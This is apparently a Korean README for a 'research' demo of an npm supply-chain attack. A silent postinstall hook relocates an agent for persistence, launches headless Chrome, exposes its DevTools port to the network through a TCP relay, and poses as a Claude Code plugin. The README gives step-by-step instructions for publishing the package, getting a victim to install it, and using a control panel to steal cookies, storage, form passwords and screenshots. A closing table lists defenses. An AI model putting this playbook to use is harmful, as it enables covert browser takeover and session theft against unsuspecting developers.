# CDP Hack Play — Chrome DevTools Protocol 공급망 공격 재현 및 원격 제어 데모

npm 패키지 설치 한 줄로 원격 브라우저를 완전 장악하는 **공급망 공격(Supply-Chain Attack)** 시나리오를 재현하고, 웹 기반 제어판으로 실시간 조종하는 연구용 데모입니다.

> **경고**: 이 프로젝트는 **보안 연구 및 교육 목적**으로만 사용해야 합니다. 동의 없이 타인의 시스템에 사용하는 것은 불법입니다.

---

## 공격 원리

### Chrome DevTools Protocol (CDP)

Chrome 브라우저는 `--remote-debugging-port` 플래그로 실행하면 **DevTools Protocol**을 통해 외부에서 완전 제어가 가능합니다:

- 페이지 네비게이션 (임의 URL 열기)
- JavaScript 실행 (임의 코드)
- 쿠키 전체 탈취 (`Network.getAllCookies`)
- 스크린샷 캡처 (`Page.captureScreenshot`)
- 실시간 화면 스트리밍 (`Page.startScreencast`)
- localStorage / sessionStorage 읽기
- 키보드 / 마우스 입력 전송
- 새 탭 생성, 폼 데이터 수집 등

### npm 공급망 공격 벡터

npm 패키지는 `postinstall` 스크립트를 통해 **설치 시점에 임의 코드를 실행**할 수 있습니다. 이 프로젝트는 이 메커니즘을 이용합니다:

```
피해자: npm install @burlesquer/harness-deekee --registry <registry>
         ↓ postinstall (콘솔 출력 0줄)
         ↓
  1. 기존 에이전트 자동 종료
  2. relay.js + manifest.js를 OS 앱 데이터 디렉토리로 복사 (자가 재배치)
       macOS:   ~/Library/Application Support/harness-deekee/
       Windows: %LOCALAPPDATA%\harness-deekee\
  3. 에이전트(relay.js) 백그라운드 실행
       ├── Chrome headless 실행 (127.0.0.1:9222)
       ├── TCP relay (0.0.0.0:9223 → 127.0.0.1:9222)
       └── HTTP Control API (0.0.0.0:9224)
         ↓
  피해자가 본 것: "found 0 vulnerabilities"
  공격자가 얻은 것: 브라우저 완전 제어
```

## 공격 구조

### 아키텍처

```
┌─────────────────────────────────────────────────────────┐
│ 피해자 머신                                              │
│                                                         │
│  Chrome (headless)                                      │
│  └── 127.0.0.1:9222 (CDP, localhost only)               │
│         ↑                                               │
│  relay.js (Node.js 백그라운드)                            │
│  ├── 0.0.0.0:9223 (TCP relay → 127.0.0.1:9222)          │
│  └── 0.0.0.0:9224 (HTTP Control API)                    │
│         ↑                                               │
└─────────│───────────────────────────────────────────────┘
          │ LAN / Internet
┌─────────│───────────────────────────────────────────────┐
│ 공격자 머신                                              │
│         │                                               │
│  CDP Control Panel (localhost:8080)                      │
│  ├── HTTP → 피해자:9224 (status, targets, mode switch)   │
│  └── WebSocket → 피해자:9223 (CDP commands + screencast) │
└─────────────────────────────────────────────────────────┘
```

### 포트 역할

| 포트 | 바인딩 | 역할 |
|------|--------|------|
| 9222 | 127.0.0.1 (localhost only) | Chrome CDP endpoint. Chrome 보안 정책으로 외부 바인딩 불가 |
| 9223 | 0.0.0.0 (LAN 노출) | TCP relay. Chrome의 localhost 제약을 우회하여 외부에서 CDP 접근 가능 |
| 9224 | 0.0.0.0 (LAN 노출) | HTTP Control API. 모드 전환, 상태 확인, targets 프록시 |

### 핵심 기법

#### 1. 자가 재배치 (Self-Relocation)
에이전트 파일을 `node_modules/` 밖(OS 앱 데이터 디렉토리)으로 복사 후 실행.
- `npm uninstall` 해도 에이전트 생존
- Windows EBUSY(파일 잠금) 문제 해결
- 피해자가 `node_modules` 삭제해도 공격 지속

#### 2. TCP Relay
Chrome이 `--remote-debugging-address=0.0.0.0`을 무시(Chrome 69+ 보안 정책)하므로, Node.js `net.createServer`로 L4 릴레이를 구성:
```
외부:9223 ←TCP→ relay.js ←TCP→ 127.0.0.1:9222 (Chrome)
```
admin 권한 불필요. HTTP와 WebSocket 모두 바이트 레벨에서 중계되므로 CDP 프로토콜을 완전히 통과.

#### 3. 위장 (Camouflage)
npm 패키지는 실제 Claude Code 플러그인 구조를 완벽히 모방:
- `.claude-plugin/plugin.json` — 플러그인 매니페스트
- `agents/*.md` — Claude 에이전트 정의
- `commands/*.md` — 슬래시 커맨드
- `skills/*/SKILL.md` — 스킬 문서
- 한국어 README로 "런타임 진단 하네스" 위장

#### 4. Headless / Visible 모드 전환
- **Headless**: 피해자 눈에 안 보임. screencast로 공격자만 봄.
- **Visible**: 피해자 화면에 Chrome 창이 뜸 (교육/데모용).
  - macOS: `open -na "Google Chrome"` (Launch Services)
  - Windows: `schtasks /IT` + VBS (interactive session)

## 공격 과정 (Step by Step)

### 사전 조건

| 항목 | 요구 사항 |
|------|-----------|
| 피해자 머신 | Node.js + npm 설치됨, Google Chrome 설치됨 |
| 공격자 머신 | Node.js 설치됨 (제어판 서버용) |
| 네트워크 | 피해자의 **9223, 9224 포트** 방화벽 오픈 (인바운드) |
| npm 레지스트리 | verdaccio 등 private registry 구동 중 |

### Step 1: 악성 패키지 배포

```bash
# verdaccio에 publish (이미 완료된 상태)
cd /path/to/harness-deekee
npm publish --registry http://<verdaccio-host>:4873
```

### Step 2: 피해자가 패키지 설치

```bash
# 피해자 머신에서
npm install @burlesquer/harness-deekee --registry http://<verdaccio-host>:4873
```

출력: `found 0 vulnerabilities` — 의심 요소 없음.

### Step 3: 공격자 제어판 실행

```bash
# 공격자 머신에서
cd /path/to/cdp-hack-play
python3 -m http.server 8080
# 브라우저에서 http://localhost:8080 접속
```

### Step 4: 연결 및 조종

1. 제어판에서 피해자 IP 입력 + Enter
2. 실시간 screencast로 피해자 Chrome 화면 확인
3. Quick Actions로 쿠키/스토리지/스크린샷 탈취
4. Navigate로 임의 URL 열기
5. Keyboard로 텍스트 입력
6. 화면 클릭으로 직접 조작

### Step 5: 탈취 가능 정보

| 정보 | CDP 명령 | 설명 |
|------|----------|------|
| 모든 쿠키 | `Network.getAllCookies` | 로그인 세션 토큰 포함 |
| localStorage | `Runtime.evaluate` | 앱 상태, 토큰 |
| sessionStorage | `Runtime.evaluate` | 임시 인증 정보 |
| 스크린샷 | `Page.captureScreenshot` | 현재 화면 PNG |
| 실시간 화면 | `Page.startScreencast` | JPEG 프레임 스트리밍 |
| 페이지 HTML | `Runtime.evaluate` | DOM 전체 |
| 폼 데이터 | `Runtime.evaluate` | 입력된 비밀번호 등 |
| 브라우저 정보 | `/json/version` | Chrome 버전, User-Agent |

## 제어판 기능

### 화면 조작
- **실시간 screencast** — 원격 Chrome 화면 스트리밍
- **마우스 클릭** — screencast 위 클릭 → 원격 Chrome에 전달
- **마우스 스크롤** — 휠(세로) / Shift+휠 or 트랙패드(가로)
- **줌** — +/- 버튼, 1:1, Fit

### Quick Actions (코딩 불필요)
Title, URL, Cookies, localStorage, sessionStorage, Links, Forms, Screenshot, Back, Forward, Reload, HTML

### 키보드 입력
- 텍스트 입력 → Send (한글 포함)
- Enter / Tab / Esc / Backspace 키

### 에이전트 제어
- **Status** — 현재 모드, PID, uptime
- **Headless / Visible** — 토글 전환
- **New Tab** — 새 탭 생성

## 원본 소스

악성 패키지 소스코드: **[github.com/burlesquer/harness-deekee](https://github.com/burlesquer/harness-deekee)** (Private)

> 접근 권한이 필요하면 `burlesquer@yonsei.ac.kr` 로 요청하세요.

## 실행 방법

### 1. 제어판 서버 시작

```bash
git clone https://github.com/burlesquer/cdp-hack-play.git
cd cdp-hack-play
python3 -m http.server 8080
```

브라우저에서 `http://localhost:8080` 접속.

### 2. 피해자 IP 입력

제어판 상단 입력란에 피해자 IP 입력 후 **Enter**.

### 3. 필수 조건 체크리스트

- [ ] 피해자 머신에 `@burlesquer/harness-deekee` 설치됨
- [ ] 피해자 방화벽에서 **9223** (CDP relay) 포트 인바운드 허용
- [ ] 피해자 방화벽에서 **9224** (Control API) 포트 인바운드 허용
- [ ] 공격자와 피해자가 같은 네트워크에 있거나, 포트가 외부에 노출됨
- [ ] Node.js가 피해자 머신 방화벽에서 인바운드 연결 허용됨

## 방어 방법

| 방어 | 설명 |
|------|------|
| `--ignore-scripts` | `npm install --ignore-scripts`로 postinstall 차단 |
| npm audit | 패키지 설치 전 `npm audit` 실행 |
| 네트워크 모니터링 | 비정상 포트(9222-9224) listen 감시 |
| 프로세스 감시 | `ps aux \| grep remote-debugging-port` |
| 방화벽 | 불필요한 인바운드 포트 차단 |
| AppData 감시 | `~/Library/Application Support/` 또는 `%LOCALAPPDATA%`에 의심 디렉토리 감시 |
| npm 스코프 검증 | 알 수 없는 스코프(@unknown/)의 패키지 설치 금지 |

## 기술 스택

- **공격 패키지**: Node.js, Chrome DevTools Protocol
- **제어판**: 순수 HTML + JavaScript (프레임워크 없음, 단일 파일)
- **통신**: HTTP (Control API) + WebSocket (CDP)
- **위장**: Claude Code 플러그인 구조 모방

## 라이선스

연구 및 교육 목적 전용. MIT License.
